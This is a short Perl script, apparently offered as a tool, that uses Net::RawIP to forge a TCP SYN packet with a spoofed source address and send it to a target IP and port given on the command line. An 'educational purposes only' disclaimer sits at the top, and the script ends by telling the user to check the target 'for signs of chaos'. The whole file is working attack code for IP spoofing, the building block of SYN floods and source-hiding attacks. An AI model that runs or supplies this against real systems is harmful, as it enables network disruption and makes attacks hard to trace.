#!/usr/bin/perl
# Disclaimer: This code is for educational purposes only.
# Unauthorized access or damage to computer systems is illegal and unethical.

use strict;
use warnings;
use Net::RawIP;

my $target_ip = $ARGV[0] || '127.0.0.1';
my $target_port = $ARGV[1] || 80;
my $spoofed_ip = $ARGV[2] || '192.168.1.100'; # Example spoofed IP

unless (@ARGV == 3) {
    print "Usage: perl packet_forger.pl <target_ip> <target_port> <spoofed_ip>\n";
    exit 1;
}

my $rawip = new Net::RawIP();

print "[*] Forging SYN packet to $target_ip:$target_port from spoofed IP $spoofed_ip\n";

# Set IP header fields
$rawip->set({
    ip => {
        saddr => $spoofed_ip,
        daddr => $target_ip,
    }
});

# Set TCP header fields for a SYN packet
$rawip->set({
    tcp => {
        source => int(rand(65535)) + 1, # Random source port
        dest => $target_port,
        syn => 1,
        window => 8192,
        seq => int(rand(0xFFFFFFFF)),
    }
});

# Send the packet
$rawip->send('tcp');

print "[*] SYN packet sent. Check your target for signs of chaos.\n";